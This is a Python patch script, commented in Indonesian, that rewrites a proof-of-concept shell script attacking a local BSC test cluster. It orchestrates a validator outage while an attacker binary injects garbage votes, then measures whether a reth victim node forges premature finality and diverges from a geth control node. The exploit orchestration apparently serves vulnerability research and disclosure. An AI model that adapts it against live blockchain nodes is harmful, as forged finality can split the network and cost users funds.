#!/usr/bin/env python3
import pathlib, shutil, datetime
p = pathlib.Path("poc.sh"); s = p.read_text()
shutil.copy(p, "poc.sh.bak-" + datetime.datetime.now().strftime("%Y%m%d-%H%M%S"))
if "OUTAGE ORCHESTRATION" in s:
    raise SystemExit("v11 sudah terpatch")

START = "# ---------------------------------------------------------------- [8/9] ATTACKER (5 fase)"
END = 'exit "${ARC:-3}"'
a = s.find(START); assert a != -1, "anchor [8/9] tidak ditemukan"
b = s.find(END, a); assert b != -1, "anchor exit tidak ditemukan"
b += len(END)

NEW = r'''# ---------------------------------------------------------------- [8/9] OUTAGE ORCHESTRATION
# Skenario realistis (pernah terjadi di BSC): 2/3 validator down -> quorum
# organik hilang -> seluruh jaringan geth membekukan finality. Victim reth
# tetap memajukan finalized dari vote garbage attacker -> DIVERGENSI vs node
# kontrol geth. Ini satu-satunya jendela forge: blok solo PERTAMA pasca-outage
# (attestation pra-kematian menaikkan justified ke head-1; vote organik utk
# head baru = 1 < quorum; garbage melengkapi hitungan).
echo "[8/9] Outage orchestration: fullnode kontrol (geth) + attacker + stop 2/3 validator..."
TL="$OUT/outage-timeline.log"; : > "$TL"

echo "    [8a] start node kontrol geth (bsc_fullnode.sh reset 0 full)..."
( cd "$DEPLOY_DIR" && bash ./bsc_fullnode.sh reset 0 full ) >"$OUT/fullnode.log" 2>&1 \
  || { echo "FATAL: bsc_fullnode.sh reset gagal — tail $OUT/fullnode.log:"; tail -10 "$OUT/fullnode.log"; exit 1; }
CRPC=""
for i in $(seq 1 90); do
  for p in $(grep -rhoE '^HTTPPort *= *[0-9]+' "$DEPLOY_DIR"/.local/fullnode*/config.toml 2>/dev/null | grep -oE '[0-9]+$' | sort -u); do
    if curl -s -m 2 -X POST -H 'Content-Type: application/json' \
      --data '{"jsonrpc":"2.0","method":"eth_blockNumber","params":[],"id":1}' \
      "http://127.0.0.1:$p" 2>/dev/null | grep -q '"result"'; then
      CRPC="http://127.0.0.1:$p"; break 2
    fi
  done
  sleep 2
done
[ -n "$CRPC" ] || { echo "FATAL: RPC fullnode kontrol tidak ditemukan (cek $OUT/fullnode.log)"; exit 1; }
echo "    kontrol RPC: $CRPC"
echo "    tunggu kontrol sync ke head victim..."
SYNCED=0; CV=-1; VV=-1
for i in $(seq 1 180); do
  CV=$(jnum "$CRPC" latest); VV=$(jnum "$VICTIM_RPC" latest)
  if [ "$CV" -ge "$VV" ] 2>/dev/null && [ "$VV" -ge 3 ] 2>/dev/null; then SYNCED=1; break; fi
  sleep 2
done
[ "$SYNCED" = "1" ] || { echo "FATAL: kontrol tidak sync (head=$CV vs victim=$VV)"; exit 1; }
echo "    kontrol synced (head=$CV)"

# [8b] baseline parity finality (kedua node sehat, sama-sama organik)
BF_V=$(jnum "$VICTIM_RPC" finalized); BF_C=$(jnum "$CRPC" finalized)
for i in $(seq 1 60); do
  [ "$BF_V" = "$BF_C" ] && [ "$BF_V" -gt 0 ] 2>/dev/null && break
  sleep 2; BF_V=$(jnum "$VICTIM_RPC" finalized); BF_C=$(jnum "$CRPC" finalized)
done
echo "    [8b] baseline: victim_finalized=$BF_V control_finalized=$BF_C head=$VV"

# [8c] attacker di background — inject tiap head baru, terus menerus
echo "    [8c] attacker background (inject per head; sync-dump tiap reconnect = bukti ingestion+propagasi)..."
ALOG="$OUT/attack-transcript.log"; : > "$ALOG"
VICTIM_RPC="$VICTIM_RPC" ADVERTISE_IP=127.0.0.1 LISTEN_PORT="$ATTACK_PORT" \
QUORUM="$QUORUM" OBSERVE_HEADS="${OBSERVE_HEADS:-2}" CONTROL_HEADS="${CONTROL_HEADS:-1}" \
ATTACK_HEADS=100000 PERSIST_HEADS=1 \
timeout 900 "$ATTACKER_BIN" >"$ALOG" 2>&1 &
APID=$!
FASE3=0
for i in $(seq 1 240); do
  grep -q 'FASE 3' "$ALOG" && { FASE3=1; break; }
  kill -0 "$APID" 2>/dev/null || break
  sleep 1
done
if [ "$FASE3" != "1" ]; then
  echo "FATAL: attacker tidak mencapai FASE 3 — tail $ALOG:"; tail -20 "$ALOG"
  kill "$APID" 2>/dev/null; exit 1
fi
echo "    FASE 3 aktif — attacker menyuntik tiap head baru"

# [8d] OUTAGE: stop 2/3 validator; monitor divergensi per detik
echo "    [8d] OUTAGE: stop validator idx1 & idx2 (node0 solo)..."
echo "=== OUTAGE START $(date) ===" >> "$TL"
( cd "$DEPLOY_DIR" && bash ./bsc_cluster.sh stop 1 >/dev/null 2>&1 || true; \
                    bash ./bsc_cluster.sh stop 2 >/dev/null 2>&1 || true )
DIV=0; MAXD=0; DIV_AT=""; AFTER=0; VH=-1
for i in $(seq 1 180); do
  VH=$(jnum "$VICTIM_RPC" latest); VF=$(jnum "$VICTIM_RPC" finalized)
  CH=$(jnum "$CRPC" latest);     CF=$(jnum "$CRPC" finalized)
  D=0
  if [ "$VF" -ge 0 ] 2>/dev/null && [ "$CF" -ge 0 ] 2>/dev/null; then D=$((VF - CF)); fi
  printf '%s head_v=%s fin_v=%s head_c=%s fin_c=%s delta=%s\n' "$(date +%H:%M:%S)" "$VH" "$VF" "$CH" "$CF" "$D" >> "$TL"
  if [ "$D" -gt 0 ] 2>/dev/null; then
    if [ "$DIV" = "0" ]; then
      DIV=1; DIV_AT="$(date +%H:%M:%S)"
      VFH=$(rpc_raw '{"jsonrpc":"2.0","method":"eth_getBlockByNumber","params":["finalized",false],"id":1}' "$VICTIM_RPC" | jq -r '.result.hash // "?"')
      CFH=$(rpc_raw '{"jsonrpc":"2.0","method":"eth_getBlockByNumber","params":["finalized",false],"id":1}' "$CRPC" | jq -r '.result.hash // "?"')
      echo "    >>> DIVERGENSI pertama: victim=$VF ($VFH) vs kontrol=$CF ($CFH) <<<" | tee -a "$TL"
    fi
    [ "$D" -gt "$MAXD" ] && MAXD=$D
    AFTER=$((AFTER + 1))
    [ "$AFTER" -ge 30 ] && break
  fi
  sleep 1
done
echo "=== OUTAGE END (monitor) $(date) ===" >> "$TL"

# [8e] pemulihan + sampel pasca-outage
echo "    [8e] pemulihan: start seluruh validator..."
( cd "$DEPLOY_DIR" && bash ./bsc_cluster.sh start >/dev/null 2>&1 || true )
for i in $(seq 1 90); do
  m_rpc_up && { VH2=$(jnum "$VICTIM_RPC" latest); [ "$VH2" -gt "$VH" ] 2>/dev/null && break; }
  sleep 2
done
sleep 25
PF_V=$(jnum "$VICTIM_RPC" finalized); PF_C=$(jnum "$CRPC" finalized)
kill "$APID" 2>/dev/null; wait "$APID" 2>/dev/null
HITS=$(grep -o 'attacker_hits=[0-9]*' "$ALOG" | tail -1 | grep -oE '[0-9]+' || echo 0)

ARC=3
if [ "$DIV" = "1" ]; then
  ARC=0
  echo ">>> PREMATURE FINALITY VIA GARBAGE VOTES: victim divergen dari jaringan (max_delta=$MAXD, pertama=$DIV_AT) <<<"
fi
echo "{\"baseline\":{\"victim\":$BF_V,\"control\":$BF_C},\"outage\":{\"max_delta\":$MAXD,\"divergence_first\":\"$DIV_AT\"},\"post_recovery\":{\"victim\":$PF_V,\"control\":$PF_C},\"attacker_hits_last\":${HITS:-0}}" \
  | tee "$OUT/outage-result.json"

# ---------------------------------------------------------------- [9/9] AFTER + summary
echo "[9/9] AFTER snapshot:"
rpc_raw '{"jsonrpc":"2.0","method":"eth_getBlockByNumber","params":["finalized",false],"id":1}' "$VICTIM_RPC" | tee -a "$OUT/after-finalized.jsonl"; echo
if [ -n "$VICTIM_PID" ]; then
  cp "$OUT/victim.log" "$OUT/victim-final.log"
else
  docker logs "$VICTIM_CTR" > "$OUT/victim-final.log" 2>&1
fi

echo "===================================================================="
if [ "$ARC" = "0" ]; then
  echo "HASIL: PREMATURE FINALITY TERFORGE + DIVERGENSI vs JARINGAN (exit=0)."
  echo "Bukti  : $OUT/outage-timeline.log  — delta>0 selama outage (victim vs geth kontrol)"
  echo "         $OUT/attack-transcript.log — injeksi per head + sync-dump attacker_hits=${HITS:-0}"
  echo "         $OUT/outage-result.json"
else
  echo "HASIL: divergensi tidak teramati (exit=3). Diagnosa urut:"
  echo "  1) tail $TL: head_v MENTOK sementara head_c maju -> victim menolak blok wiggle solo;"
  echo "     konfirmasi: grep -c 'backoff period' $OUT/victim-final.log"
  echo "  2) fin_v == fin_c sejak awal -> jendela gate (justified==head-1) tak terbuka;"
  echo "     cek attestation blok solo: eth_getBlockByNumber head_c via $CRPC (panjang extraData)"
  echo "  3) attacker_hits=0 -> sesi bsc/2 tak aktif (grep ESTABLISHED $ALOG)"
fi
echo "Artefak : $OUT/"
echo "Teardown: ./poc.sh clean"
echo "===================================================================="
exit "$ARC"'''

s = s[:a] + NEW + s[b:]

s = s.replace(
    "# Exit     : 0 = premature finality terforge | 3 = tidak teramati | 1 = setup gagal",
    "# Exit     : 0 = premature finality + divergensi jaringan | 3 = tidak teramati | 1 = setup gagal")

p.write_text(s)
print("[+] [8/9]-[9/9] -> OUTAGE ORCHESTRATION (kontrol geth + attacker bg + stop 2/3 + timeline)")
